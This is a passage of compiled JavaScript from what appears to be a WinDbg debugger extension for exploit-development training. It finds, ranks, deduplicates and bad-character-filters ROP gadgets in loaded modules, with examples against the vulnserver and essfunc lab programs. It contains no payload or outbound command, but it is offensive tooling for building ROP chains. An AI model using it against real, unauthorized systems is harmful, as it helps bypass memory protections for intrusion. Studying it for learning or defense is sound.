        const modules = allModules.filter((module) => module === target || selectedNames.has(module.name.toLowerCase()));
        const incompleteReasons = [];
        const targetSha256 = (target == null ? void 0 : target.path) ? hashFile(target.path) : void 0;
        const targetHeaderSha256 = target ? hashLoadedHeaders(target.base) : void 0;
        if (!target) incompleteReasons.push("target executable identity is unavailable");
        if (!targetSha256 && !targetHeaderSha256) incompleteReasons.push("neither the target executable nor its loaded headers could be read");
        const gadgets = scope.gadgetAddresses.flatMap((address) => {
          var _a2;
          const module = allModules.find((entry) => address >= entry.base && address < entry.base + entry.size);
          const read = this.readMemory(address, 16);
          if (!read.ok) {
            incompleteReasons.push(read.error.message);
            return [];
          }
          return [{ address, module: (_a2 = module == null ? void 0 : module.name) != null ? _a2 : "", rva: module ? address - module.base : address, bytes: read.value, instructions: [] }];
        });
        const protections = scope.protectionAddresses.flatMap((address) => {
          const result3 = this.queryProtection(address);
          if (!result3.ok) {
            incompleteReasons.push(result3.error.message);
            return [];
          }
          return [{ address, region: result3.value }];
        });
        const is64 = getPointerSize() === 8;
        return ok({
          processId: (_d = bigintValue((_c = process.Id) != null ? _c : process.ProcessId)) != null ? _d : BigInt(0),
          threadId: (_f = bigintValue((_e = thread.Id) != null ? _e : thread.ThreadId)) != null ? _f : BigInt(0),
          architecture: is64 ? "x64" : "x86",
          pointerSize: is64 ? 8 : 4,
          targetPath: (_h = (_g = target == null ? void 0 : target.path) != null ? _g : scope.targetPath) != null ? _h : "",
          targetSha256,
          targetHeaderSha256,
          complete: incompleteReasons.length === 0,
          incompleteReasons,
          modules,
          gadgets,
          protections
        });
      } catch (error2) {
        return fail("fingerprint-failed", error2 instanceof Error ? error2.message : String(error2));
      }
    }
    queryProtection(address) {
      const evidence = memoryRegion(address);
      if (evidence.baseAddress === void 0 || evidence.regionSize === void 0 || evidence.raw.protection === void 0) {
        return fail("protection-unavailable", evidence.warnings.join("; ") || "Memory protection is unavailable.");
      }
      const decoded = decodeProtectValue(evidence.raw.protection);
      return ok(__spreadValues({ base: evidence.baseAddress, size: evidence.regionSize, protect: evidence.raw.protection }, decoded));
    }
  };

  // src/rop/corpus_store.ts
  var CORPUS_EXPORT_SCHEMA_VERSION = "v2";
  var LEGACY_CORPUS_EXPORT_SCHEMA_VERSION = "v1";
  function isGadget(value) {
    if (!value || typeof value !== "object") return false;
    const gadget = value;
    return gadget.schemaVersion === "v1" && typeof gadget.canonicalId === "string" && Array.isArray(gadget.instructions) && Array.isArray(gadget.locations) && Array.isArray(gadget.categories) && !!gadget.semanticSummary && Array.isArray(gadget.capabilities);
  }
  function reviver(_key, value) {
    if (value && typeof value === "object" && "$set" in value) {
      const encoded = value;
      if (Array.isArray(encoded.$set)) return new Set(encoded.$set);
    }
    return value;
  }
  function isFingerprint(value) {
    if (!value || typeof value !== "object") return false;
    const candidate = value;
    return Array.isArray(candidate.modules) && Array.isArray(candidate.samples) && candidate.modules.every((module) => module && typeof module.name === "string" && typeof module.path === "string" && typeof module.base === "number" && typeof module.size === "number") && candidate.samples.every((sample) => sample && typeof sample.address === "number" && Array.isArray(sample.bytes) && sample.bytes.every((byte) => typeof byte === "number"));
  }
  function isCompactGadget(value) {
    if (!value || typeof value !== "object") return false;
    const gadget = value;
    return Array.isArray(gadget.instructions) && gadget.instructions.length > 0 && gadget.instructions.every((instruction) => typeof instruction === "string" && instruction.trim().length > 0) && Array.isArray(gadget.locations) && gadget.locations.every((location) => location && typeof location === "object");
  }
  function compactGadget(gadget) {
    return {
      // Semantic summaries, classifications, scores, and capabilities are all
      // deterministic products of these instructions. Persisting them made an
      // archive much larger without preserving any additional corpus input.
      instructions: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText),
      locations: gadget.locations
    };
  }
  function rehydrateGadget(stored) {
    var _a, _b, _c, _d, _e, _f;
    const instructions = stored.instructions.map((instruction) => parseInstruction(instruction));
    const firstLocation = (_a = stored.locations[0]) != null ? _a : {};
    const sequence = {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      id: `corpus:${stored.instructions.join(" ; ")}`,
      source: {
        kind: "corpus-import",
        name: (_b = firstLocation.source) != null ? _b : "corpus-import",
        format: "corpus",
        version: "v2"
      },
      originalText: stored.instructions.join(" ; "),
      instructions,
      provenance: {
        module: firstLocation.module,
        section: firstLocation.section,
        virtualAddress: firstLocation.virtualAddress,
        fileOffset: firstLocation.fileOffset,
        executable: (_c = firstLocation.executable) != null ? _c : "UNKNOWN",
        writable: (_d = firstLocation.writable) != null ? _d : "UNKNOWN",
        aslr: (_e = firstLocation.aslr) != null ? _e : "UNKNOWN",
        rebaseable: (_f = firstLocation.rebaseable) != null ? _f : "UNKNOWN"
      }
    };
    const semanticSummary = composeSemanticSequence(sequence);
    const classification = buildRopGadget(semanticSummary);
    const scoring = scoreSemanticSequence(semanticSummary, classification.categories);
    return {
      schemaVersion: ROP_SCHEMA_VERSION,
      canonicalId: canonicalizeSequenceForPolicy(sequence),
      instructions,
      locations: stored.locations,
      semanticSummary,
      categories: classification.categories,
      score: scoring.score,
      scoreReasons: scoring.scoreReasons,
      classificationReasons: classification.classificationReasons,
      capabilities: deriveCapabilities(semanticSummary, classification.categories)
    };
  }
  function exportCorpus(index, fingerprint) {
    const stored = {
      schemaVersion: CORPUS_EXPORT_SCHEMA_VERSION,
      gadgets: index.gadgets.map(compactGadget),
      fingerprint
    };
    return JSON.stringify(stored);
  }
  function importCorpus(text) {
    var _a;
    let parsed;
    try {
      parsed = JSON.parse(text, reviver);
    } catch (_error) {
      throw new Error("ROP corpus JSON is invalid.");
    }
    if (!parsed || typeof parsed !== "object") throw new Error("ROP corpus JSON must contain an object.");
    const stored = parsed;
    if (stored.schemaVersion !== CORPUS_EXPORT_SCHEMA_VERSION && stored.schemaVersion !== LEGACY_CORPUS_EXPORT_SCHEMA_VERSION) {
      throw new Error(`Unsupported ROP corpus schema '${String((_a = stored.schemaVersion) != null ? _a : "missing")}'.`);
    }
    if (!Array.isArray(stored.gadgets) || !isFingerprint(stored.fingerprint)) {
      throw new Error("ROP corpus JSON is missing gadgets or fingerprint data.");
    }
    const gadgets = stored.schemaVersion === CORPUS_EXPORT_SCHEMA_VERSION ? stored.gadgets.every(isCompactGadget) ? stored.gadgets.map(rehydrateGadget) : void 0 : stored.gadgets.every(isGadget) ? stored.gadgets : void 0;
    if (!gadgets) throw new Error("ROP corpus JSON is missing gadgets or fingerprint data.");
    return {
      schemaVersion: CORPUS_EXPORT_SCHEMA_VERSION,
      index: buildCapabilities(gadgets),
      fingerprint: stored.fingerprint
    };
  }
  function sameBytes3(left, right) {
    return left.length === right.length && left.every((byte, index) => byte === right[index]);
  }
  function validateCorpus(imported, live) {
    const reasons = [];
    for (const expected of imported.fingerprint.modules) {
      const observed = live.modules.find((module) => module.name === expected.name && module.path === expected.path);
      if (!observed || observed.base !== expected.base || observed.size !== expected.size) {
        reasons.push(`module ${expected.name} mapping changed`);
      }
    }
    for (const expected of imported.fingerprint.samples) {
      const observed = live.samples.find((sample) => sample.address === expected.address);
      if (!observed || !sameBytes3(expected.bytes, observed.bytes)) {
        reasons.push(`gadget bytes changed at 0x${expected.address.toString(16)}`);
      }
    }
    return { valid: reasons.length === 0, reasons };
  }

  // src/semantics/rpplus-provider.ts
  function defaultSource() {
    return {
      kind: "source-adapter",
      name: "rp++",
      format: "rp++",
      version: "v1"
    };
  }
  function defaultProvenance() {
    return {
      executable: "UNKNOWN",
      writable: "UNKNOWN",
      aslr: "UNKNOWN",
      rebaseable: "UNKNOWN"
    };
  }
  function parseAddress(line) {
    const match = line.match(/^\s*0x([0-9a-fA-F]+)\s*:/);
    if (!match) {
      return void 0;
    }
    const value = Number.parseInt(match[1], 16);
    return Number.isFinite(value) ? value : void 0;
  }
  function splitInstructionParts(line) {
    const colon = line.indexOf(":");
    if (colon < 0) {
      return [];
    }
    const body = line.slice(colon + 1).trim();
    return body.split(";").map((part) => part.trim()).filter((part) => part.length > 0).filter((part) => !/^\(\d+\s+found\)$/i.test(part));
  }
  function isBannerLine(line) {
    const trimmed = line.trim();
    if (!trimmed) {
      return true;
    }
    if (!/^0x[0-9a-fA-F]+\s*:/.test(trimmed)) {
      return true;
    }
    return false;
  }
  function parseRpPlusSequences(text, options = {}) {
    const lines = text.split(/\r?\n/);
    const source = __spreadValues(__spreadValues({}, defaultSource()), options.source);
    const provenance2 = __spreadValues(__spreadValues({}, defaultProvenance()), options.provenance);
    const sequences = [];
    for (const line of lines) {
      if (isBannerLine(line)) {
        if (options.preserveEmptyLines && line.trim().length === 0) {
          continue;
        }
        if (!/^0x[0-9a-fA-F]+\s*:/.test(line.trim())) {
          continue;
        }
      }
      const address = parseAddress(line);
      if (address === void 0) {
        continue;
      }
      const parts = splitInstructionParts(line);
      if (parts.length === 0) {
        continue;
      }
      const instructions = parts.map((part) => parseInstruction(part));
      const canonical = canonicalizeTextSequence(parts.join(" ; "));
      sequences.push({
        schemaVersion: SEMANTIC_SCHEMA_VERSION,
        id: `rp++:${address.toString(16).padStart(8, "0")}:${canonical}`,
        source,
        originalText: line.trim(),
        instructions,
        provenance: __spreadProps(__spreadValues({}, provenance2), {
          virtualAddress: address
        })
      });
    }
    return sequences;
  }

  // src/rop/index.ts
  function locationFromSequence(sequence) {
    return {
      module: sequence.provenance.module,
      section: sequence.provenance.section,
      virtualAddress: sequence.provenance.virtualAddress,
      fileOffset: sequence.provenance.fileOffset,
      executable: sequence.provenance.executable,
      writable: sequence.provenance.writable,
      aslr: sequence.provenance.aslr,
      rebaseable: sequence.provenance.rebaseable,
      source: sequence.source.name
    };
  }
  function buildRopGadgetFromSequence(sequence, arch = "x86") {
    const semanticSummary = composeSemanticSequence(sequence, arch);
    const classification = buildRopGadget(semanticSummary);
    const scoring = scoreSemanticSequence(semanticSummary, classification.categories);
    const capabilities = deriveCapabilities(semanticSummary, classification.categories);
    return {
      schemaVersion: ROP_SCHEMA_VERSION,
      canonicalId: canonicalizeSequenceForPolicy(sequence),
      instructions: sequence.instructions,
      locations: [locationFromSequence(sequence)],
      semanticSummary,
      categories: classification.categories,
      score: scoring.score,
      scoreReasons: scoring.scoreReasons,
      classificationReasons: classification.classificationReasons,
      capabilities
    };
  }
  function dedupeRopGadgets(gadgets) {
    const byCanonicalId = /* @__PURE__ */ new Map();
    for (const gadget of gadgets) {
      const existing = byCanonicalId.get(gadget.canonicalId);
      if (!existing) {
        byCanonicalId.set(gadget.canonicalId, gadget);
        continue;
      }
      existing.locations.push(...gadget.locations);
    }
    return [...byCanonicalId.values()];
  }
  function buildRopIndexFromSequences(sequences, arch = "x86") {
    const gadgets = dedupeRopGadgets([...sequences].map((sequence) => buildRopGadgetFromSequence(sequence, arch)));
    const byCanonicalId = /* @__PURE__ */ new Map();
    for (const gadget of gadgets) {
      byCanonicalId.set(gadget.canonicalId, gadget);
    }
    return { gadgets, byCanonicalId };
  }
  function buildRopIndexFromRpPlusText(text, options = {}, arch = "x86") {
    return buildRopIndexFromSequences(parseRpPlusSequences(text, options), arch);
  }
  function buildCapabilityIndexFromRpPlusText(text, options = {}, arch = "x86") {
    return buildCapabilityIndex(buildRopIndexFromRpPlusText(text, options, arch));
  }
  function buildCapabilityIndex(index) {
    return buildCapabilities(index.gadgets);
  }
  function mergeCapabilityIndexes(indexes) {
    const gadgets = dedupeRopGadgets([...indexes].flatMap((index) => index.gadgets));
    return buildCapabilities(gadgets);
  }
  function buildCapabilityIndexFromSequences(sequences, arch = "x86") {
    return buildCapabilities(buildRopIndexFromSequences(sequences, arch).gadgets);
  }
  function filterCorpusByBadchars(corpus, badchars) {
    const { kept, removedCount } = filterGadgetsByBadchars(corpus.gadgets, badchars);
    return { filtered: buildCapabilities(kept), removedCount };
  }
  function filterGadgetsByBadchars(gadgets, badchars) {
    if (badchars.length === 0) return { kept: gadgets, removedCount: 0 };
    const bad = new Set(badchars.map((b) => b & 255));
    function addressClean(addr) {
      for (let i = 0; i < 4; i++) {
        if (bad.has(addr >>> i * 8 & 255)) return false;
      }
      return true;
    }
    let removedCount = 0;
    const kept = [];
    for (const gadget of gadgets) {
      const cleanLocations = gadget.locations.filter(
        (loc) => loc.virtualAddress === void 0 || addressClean(loc.virtualAddress)
      );
      if (cleanLocations.length > 0) {
        kept.push(__spreadProps(__spreadValues({}, gadget), { locations: cleanLocations }));
      } else {
        removedCount++;
      }
    }
    return { kept, removedCount };
  }

  // src/commands/rop.ts
  function readCandidate(address, size) {
    try {
      return readMemory(address, size);
    } catch (_error) {
      return void 0;
    }
  }
  function normalizeScan(options) {
    var _a, _b, _c;
    return {
      module: options.module,
      executableOnly: (_a = options.executableOnly) != null ? _a : true,
      maxResults: Math.min((_b = options.maxResults) != null ? _b : 50, 200),
      mode: (_c = options.mode) != null ? _c : "fast"
    };
  }
  function normalizeRopSuggest(options) {
    var _a, _b;
    return __spreadProps(__spreadValues({}, normalizeScan(options)), {
      engine: (_a = options.engine) != null ? _a : "legacy",
      badchars: Array.isArray(options.badchars) ? options.badchars : [],
      cleanRet: (_b = options.cleanRet) != null ? _b : false
    });
  }
  function validationPass(flags) {
    return flags.decoded && Boolean(flags.mnemonicMatch) && flags.executable;
  }
  function addressBadcharFree2(address, badchars, pointerSize = 4) {
    if (badchars.length === 0) return true;
    const bad = new Set(badchars.map((b) => b & 255));
    const byteMask = BigInt(255);
    for (let i = 0; i < pointerSize; i++) {
      if (bad.has(Number(address >> BigInt(i * 8) & byteMask))) return false;
    }
    return true;
  }
  function collectValidatedPatternHits(pattern, options) {
    var _a;
    const pointerSize = getPointerSize();
    const scan = scanPattern(
      {
        module: options.module,
        executableOnly: options.executableOnly,
        maxResults: options.maxResults,
        chunkSize: options.mode === "thorough" ? 4096 : 16384
      },
      Uint8Array.from(pattern.bytes)
    );
    const hits = [];
    for (const hit of scan.hits) {
      const candidate = readCandidate(hit, pattern.bytes.length);
      if (!candidate) {
        continue;
      }
      const validated = validateInstructionCandidateForPointerSize(candidate, true, true, pointerSize);
      if (!validationPass(validated.flags)) {
        continue;
      }
      hits.push({
        address: hit,
        pattern,
        mnemonic: (_a = validated.mnemonic) != null ? _a : pattern.mnemonic,
        bytes: pattern.bytes
      });
    }
    return {
      hits,
      warnings: scan.warnings.map((warning) => `${warning.region}: ${warning.message}`),
      stats: scan.stats
    };
  }
  function scanForPattern(name, pattern, options) {
    const pointerSize = getPointerSize();
    const { hits, warnings, stats } = collectValidatedPatternHits(pattern, options);
    const findings = hits.map((hit) => ({
      address: hit.address,
      bytes: hit.bytes,
      mnemonic: hit.mnemonic,
      pattern: hit.pattern.name
    }));
    const rows = hits.map((hit) => ({
      address: formatAddress(hit.address, pointerSize),
      mnemonic: hit.mnemonic,
      bytes: hit.bytes.map((b) => b.toString(16).toUpperCase().padStart(2, "0")).join(" "),
      py: `0x${hit.address.toString(16).toUpperCase()}`
    })).sort((a, b) => a.address < b.address ? -1 : 1);
    if (rows.length > 0) {
      section(name);
      table(
        [
          { key: "address", header: "Address", width: 18 },
          { key: "mnemonic", header: "Mnemonic", width: 18 },
          { key: "bytes", header: "Bytes", width: 16 },
          { key: "py", header: "Python", width: 14 }
        ],
        rows
      );
    }
    return {
      command: name,
      args: options,
      success: true,
      findings,
      warnings,
      errors: [],
      stats
    };
  }
  function buildSequenceFromHit(hit) {
    const instructions = hit.pattern.mnemonic.split(" ; ").map((part) => parseInstruction(part));
    const moduleInfo = findModuleByAddress(hit.address);
    const provenance2 = {
      module: moduleInfo == null ? void 0 : moduleInfo.name,
      section: moduleInfo ? ".text" : void 0,
      // Keep the full address — user-mode x64 VAs fit in a JS number (< 2^53).
      // The old `& 0xffffffff` truncated every x64 gadget address.
      virtualAddress: Number(hit.address),
      fileOffset: void 0,
      executable: "EXACT",
      writable: "UNKNOWN",
      aslr: "UNKNOWN",
      rebaseable: "UNKNOWN"
    };
    const source = {
      kind: "rop-suggest",
      name: "semantic-backend",
      format: "synthetic",
      version: "v1"
    };
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      id: `rop-suggest:${hit.pattern.name}:${hit.address.toString(16)}:${instructions.map((instruction) => instruction.normalizedText).join(" | ")}`,
      source,
      originalText: hit.pattern.mnemonic,
      instructions,
      provenance: provenance2
    };
  }
  function runSemanticRopSuggest(options) {
    var _a, _b, _c, _d, _e, _f, _g, _h, _i, _j;
    const pointerSize = getPointerSize();
    const combinedWarnings = [];
    const allHits = [];
    let combinedStats = { sectionsScanned: 0, chunksRead: 0, chunksSkipped: 0, results: 0, stoppedEarly: 0 };
    for (const pattern of knownPatternsForPointerSize(pointerSize)) {
      const result3 = collectValidatedPatternHits(pattern, options);
      allHits.push(...result3.hits);
      combinedWarnings.push(...result3.warnings);
      combinedStats = {
        sectionsScanned: combinedStats.sectionsScanned + ((_b = (_a = result3.stats) == null ? void 0 : _a.sectionsScanned) != null ? _b : 0),
        chunksRead: combinedStats.chunksRead + ((_d = (_c = result3.stats) == null ? void 0 : _c.chunksRead) != null ? _d : 0),
        chunksSkipped: combinedStats.chunksSkipped + ((_f = (_e = result3.stats) == null ? void 0 : _e.chunksSkipped) != null ? _f : 0),
        results: combinedStats.results + ((_h = (_g = result3.stats) == null ? void 0 : _g.results) != null ? _h : 0),
        stoppedEarly: combinedStats.stoppedEarly + ((_j = (_i = result3.stats) == null ? void 0 : _i.stoppedEarly) != null ? _j : 0)
      };
    }
    const index = buildRopIndexFromSequences(allHits.map((hit) => buildSequenceFromHit(hit)), archForPointerSize(pointerSize));
    let gadgets = [...index.gadgets].sort((left, right) => {
      var _a2, _b2, _c2, _d2;
      if (left.score !== right.score) {
        return right.score - left.score;
      }
      const leftAddress = (_b2 = (_a2 = left.locations[0]) == null ? void 0 : _a2.virtualAddress) != null ? _b2 : 0;
      const rightAddress = (_d2 = (_c2 = right.locations[0]) == null ? void 0 : _c2.virtualAddress) != null ? _d2 : 0;
      return leftAddress - rightAddress;
    });
    let badcharFiltered = 0;
    if (options.badchars.length > 0) {
      const before = gadgets.length;
      gadgets = gadgets.filter((gadget) => {
        var _a2;
        const addr = (_a2 = gadget.locations[0]) == null ? void 0 : _a2.virtualAddress;
        return addr === void 0 || addressBadcharFree2(BigInt(addr), options.badchars, pointerSize);
      });
      badcharFiltered = before - gadgets.length;
    }
    let cleanRetFiltered = 0;
    if (options.cleanRet) {
      const before = gadgets.length;
      gadgets = gadgets.filter((gadget) => retImmBytes(gadget) === 0);
      cleanRetFiltered = before - gadgets.length;
    }
    const rows = gadgets.map((gadget, idx) => {
      var _a2, _b2;
      const firstLocation = gadget.locations[0];
      const address = BigInt((_a2 = firstLocation == null ? void 0 : firstLocation.virtualAddress) != null ? _a2 : 0);
      const retN = retImmBytes(gadget);
      return {
        rank: `${idx + 1}`,
        address: formatAddress(address, pointerSize),
        mnemonic: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
        category: (_b2 = gadget.categories[0]) != null ? _b2 : "UNKNOWN",
        retN: retN < 0 ? "?" : retN === 0 ? "0" : `${retN}`,
        score: `${gadget.score}`,
        python: `0x${address.toString(16).toUpperCase()}`,
        locations: `${gadget.locations.length}`
      };
    });
    section("ROP Suggestions (semantic)");
    if (rows.length === 0) {
      print("No semantic gadget suggestions found.");
    } else {
      table(
        [
          { key: "rank", header: "Rank", width: 6 },
          { key: "address", header: "Address", width: 18 },
          { key: "mnemonic", header: "Mnemonic", width: 28 },
          { key: "category", header: "Category", width: 18 },
          { key: "retN", header: "RetN", width: 6 },
          { key: "score", header: "Score", width: 6 },
          { key: "locations", header: "Locs", width: 6 },
          { key: "python", header: "Python", width: 14 }
        ],
        rows
      );
    }
    if (badcharFiltered > 0) info(`${badcharFiltered} gadget(s) hidden \u2014 address contains badchar byte(s).`);
    if (cleanRetFiltered > 0) info(`${cleanRetFiltered} gadget(s) hidden \u2014 cleanRet filter (ret N > 0).`);
    info("Semantic backend selected; duplicate gadgets are merged by canonical IR.");
    whyItMatters("Semantic gadget suggestions improve ranking, deduplication, and explainability.");
    return {
      command: "rop_suggest",
      args: options,
      success: true,
      findings: gadgets,
      warnings: combinedWarnings,
      errors: [],
      stats: __spreadProps(__spreadValues({}, combinedStats), { canonicalResults: gadgets.length })
    };
  }
  function runLegacyRopSuggest(options, initialWarnings = []) {
    var _a, _b, _c, _d, _e, _f, _g, _h, _i, _j;
    const combinedFindings = [];
    const combinedWarnings = [...initialWarnings];
    let combinedStats = { sectionsScanned: 0, chunksRead: 0, chunksSkipped: 0, results: 0, stoppedEarly: 0 };
    const pointerSize = getPointerSize();
    for (const pattern of knownPatternsForPointerSize(pointerSize)) {
      const result3 = scanForPattern(`ROP Suggest: ${pattern.name}`, pattern, options);
      combinedFindings.push(
        ...result3.findings.map((finding) => __spreadProps(__spreadValues({}, finding), { pattern: pattern.name }))
      );
      combinedWarnings.push(...result3.warnings);
      combinedStats = {
        sectionsScanned: combinedStats.sectionsScanned + ((_b = (_a = result3.stats) == null ? void 0 : _a.sectionsScanned) != null ? _b : 0),
        chunksRead: combinedStats.chunksRead + ((_d = (_c = result3.stats) == null ? void 0 : _c.chunksRead) != null ? _d : 0),
        chunksSkipped: combinedStats.chunksSkipped + ((_f = (_e = result3.stats) == null ? void 0 : _e.chunksSkipped) != null ? _f : 0),
        results: combinedStats.results + ((_h = (_g = result3.stats) == null ? void 0 : _g.results) != null ? _h : 0),
        stoppedEarly: combinedStats.stoppedEarly + ((_j = (_i = result3.stats) == null ? void 0 : _i.stoppedEarly) != null ? _j : 0)
      };
    }
    whyItMatters("Validated gadget suggestions reduce false positives during ROP chain construction.");
    return {
      command: "rop_suggest",
      args: options,
      success: true,
      findings: combinedFindings,
      warnings: combinedWarnings,
      errors: [],
      stats: combinedStats
    };
  }
  function createRopCommands() {
    const rop = {
      name: "rop",
      description: "ROP helper entrypoint and module triage.",
      usage: "dx @$osed().rop.find(module?, maxResults?, executableOnly?, mode?)",
      examples: ["dx @$osed().rop.find()", 'dx @$osed().rop.find("essfunc")'],
      schema: {
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" }
      },
      execute(options) {
        const modules = listModulesWithMitigations(options.module);
        section("ROP Module Scope");
        table(
          [
            { key: "name", header: "Module", width: 18 },
            { key: "base", header: "Base", width: 18 },
            { key: "size", header: "Size", width: 10 }
          ],
          modules.map((module) => ({
            name: module.name,
            base: formatAddress(module.base, 8),
            size: `0x${module.size.toString(16).toUpperCase()}`
          }))
        );
        info("Use find_bytes or rop_suggest for bounded gadget discovery.");
        whyItMatters("ROP planning starts with selecting stable module memory ranges.");
        return {
          command: "rop",
          args: options,
          success: true,
          findings: modules,
          warnings: [],
          errors: []
        };
      }
    };
    const findBytes = {
      name: "find_bytes",
      description: "Find byte sequence hits in PE sections of a loaded module.",
      usage: "dx @$osed().find_bytes(module, bytes, maxResults?, executableOnly?, mode?, badchars?)",
      examples: [
        'dx @$osed().find_bytes("vulnserver", "FF E4")',
        'dx @$osed().find_bytes("essfunc", "58 C3", 25)',
        'dx @$osed().find_bytes({module: "essfunc", bytes: [0x58, 0xc3], badchars: [0,0xa,0xd]})'
      ],
      schema: {
        module: { type: "string", required: true },
        bytes: { type: "array", elementType: "number", required: true },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" },
        badchars: { type: "array", elementType: "number" }
      },
      execute(options) {
        const bytes = options.bytes;
        if (bytes.length === 0 || bytes.some((value) => !Number.isInteger(value) || value < 0 || value > 255)) {
          throw new Error("bytes must contain 0x00..0xFF integers.");
        }
        const badchars = Array.isArray(options.badchars) ? options.badchars : [];
        const scanOpts = normalizeScan(options);
        const scan = scanPattern(
          {
            module: options.module,
            executableOnly: scanOpts.executableOnly,
            maxResults: scanOpts.maxResults,
            chunkSize: scanOpts.mode === "thorough" ? 4096 : 16384
          },
          Uint8Array.from(bytes)
        );
        let hits = scan.hits;
        let badcharFiltered = 0;
        if (badchars.length > 0) {
          const before = hits.length;
          hits = hits.filter((hit) => addressBadcharFree2(hit, badchars, getPointerSize()));
          badcharFiltered = before - hits.length;
        }
        const pointerSize = getPointerSize();
        const rows = hits.map((hit) => ({
          address: formatAddress(hit, pointerSize),
          python: `0x${hit.toString(16).toUpperCase()}`
        }));
        section("Find Bytes");
        table(
          [
            { key: "address", header: "Address", width: 18 },
            { key: "python", header: "Python", width: 18 }
          ],
          rows
        );
        for (const warning of scan.warnings) {
          warn(`${warning.region}: ${warning.message}`);
        }
        if (badcharFiltered > 0) {
          info(`${badcharFiltered} hit(s) hidden \u2014 address contains badchar byte(s).`);
        }
        if (scan.stats.sectionsScanned > 0 && hits.length === 0) {
          info(
            `Scanned ${scan.stats.sectionsScanned} section(s) in ${scan.stats.chunksRead} readable chunk(s); no byte matches found.`
          );
          info(
            scanOpts.executableOnly ? "Scope: executable PE sections in the matched module only; this does not search stack, heap, or other live process buffers." : "Scope: PE sections in the matched module only; this does not search stack, heap, or other live process buffers."
          );
        }
        whyItMatters("Targeted byte matches accelerate practical gadget and pivot discovery.");
        return {
          command: "find_bytes",
          args: options,
          success: true,
          findings: hits,
          warnings: scan.warnings.map((warning) => `${warning.region}: ${warning.message}`),
          errors: [],
          stats: scan.stats
        };
      }
    };
    const ropSuggest = {
      name: "rop_suggest",
      description: "Suggest common exploit-friendly gadget patterns.",
      usage: "dx @$osed().rop_suggest(module?, maxResults?, executableOnly?, mode?, engine?, badchars?, cleanRet?)",
      examples: [
        'dx @$osed().rop_suggest("essfunc")',
        'dx @$osed().rop_suggest("essfunc", 50, true, "fast", "semantic")',
        'dx @$osed().rop_suggest({module: "essfunc", engine: "semantic", badchars: [0,0xa,0xd], cleanRet: true})'
      ],
      schema: {
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" },
        engine: { type: "string", enum: ["legacy", "semantic"], default: "legacy" },
        badchars: { type: "array", elementType: "number" },
        cleanRet: { type: "boolean", default: false }
      },
      execute(options) {
        const scanOptions = normalizeRopSuggest(options);
        if (scanOptions.engine === "semantic") {
          return runSemanticRopSuggest(scanOptions);
        }
        return runLegacyRopSuggest(scanOptions);
      }
    };
    const retnGadgets = {
      name: "retn",
      description: "Scan for retn N gadgets that pop N bytes before returning.",
      usage: "dx @$osed().retn(module?, maxResults?, executableOnly?, mode?, badchars?)",
      examples: [
        'dx @$osed().retn("essfunc")',
        'dx @$osed().retn("essfunc", 100)',
        'dx @$osed().retn({module: "essfunc", badchars: [0,0xa,0xd]})'
      ],
      schema: {
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" },
        badchars: { type: "array", elementType: "number" }
      },
      execute(options) {
        var _a, _b;
        const pointerSize = getPointerSize();
        const maxResults = Math.min((_a = options.maxResults) != null ? _a : 50, 200);
        const executableOnly = (_b = options.executableOnly) != null ? _b : true;
        const moduleFilter = options.module;
        const chunkSize = options.mode === "thorough" ? 4096 : 16384;
        const badchars = Array.isArray(options.badchars) ? options.badchars : [];
        const scan = scanPattern(
          { module: moduleFilter, executableOnly, maxResults: 200, chunkSize },
          Uint8Array.from([194])
        );
        const warnings = [...scan.warnings.map((w) => `${w.region}: ${w.message}`)];
        const groups = /* @__PURE__ */ new Map();
        for (const hit of scan.hits) {
          if (badchars.length > 0 && !addressBadcharFree2(hit, badchars, pointerSize)) continue;
          const bytes = tryReadMemory(hit, 3);
          if (!bytes || bytes.length < 3 || bytes[0] !== 194) continue;
          const n = bytes[1] | bytes[2] << 8;
          if (n === 0) continue;
          const existing = groups.get(n);
          if (existing) {
            existing.count += 1;
          } else {
            groups.set(n, { first: hit, count: 1 });
          }
        }
        const sorted = [...groups.entries()].sort(([a], [b]) => a - b).slice(0, maxResults);
        const findings = sorted.map(([n, { first, count }]) => ({ n, address: first, count }));
        const rows = findings.map(({ n, address, count }) => ({
          n: `0x${n.toString(16).toUpperCase().padStart(4, "0")}`,
          decimal: n.toString(),
          count: count.toString(),
          address: formatAddress(address, pointerSize),
          python: `0x${address.toString(16).toUpperCase()}`
        }));
        section("RETN N Gadgets");
        if (rows.length === 0) {
          print("No retn N gadgets found.");
        } else {
          table(
            [
              { key: "n", header: "N (hex)", width: 8 },
              { key: "decimal", header: "N (dec)", width: 8 },
              { key: "count", header: "Count", width: 6 },
              { key: "address", header: "Address", width: 18 },
              { key: "python", header: "Python", width: 14 }
            ],
            rows
          );
        }
        whyItMatters("retn N pops N bytes before returning \u2014 used to skip arguments in stdcall ROP chains.");
        return {
          command: "retn",
          args: options,
          success: true,
          findings,
          warnings,
          errors: [],
          stats: scan.stats
        };
      }
    };
    const addEsp = {
      name: "add_esp",
      description: "Scan for add esp, N ; ret gadgets used to skip stack slots in ROP chains.",
      usage: "dx @$osed().add_esp(module?, maxResults?, executableOnly?, mode?, badchars?)",
      examples: [
        'dx @$osed().add_esp("essfunc")',
        'dx @$osed().add_esp("essfunc", 100)',
        'dx @$osed().add_esp({module: "essfunc", badchars: [0,0xa,0xd]})'
      ],
      schema: {
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" },
        badchars: { type: "array", elementType: "number" }
      },
      execute(options) {
        var _a, _b, _c, _d, _e, _f, _g, _h, _i, _j, _k, _l, _m, _n, _o, _p, _q, _r;
        const pointerSize = getPointerSize();
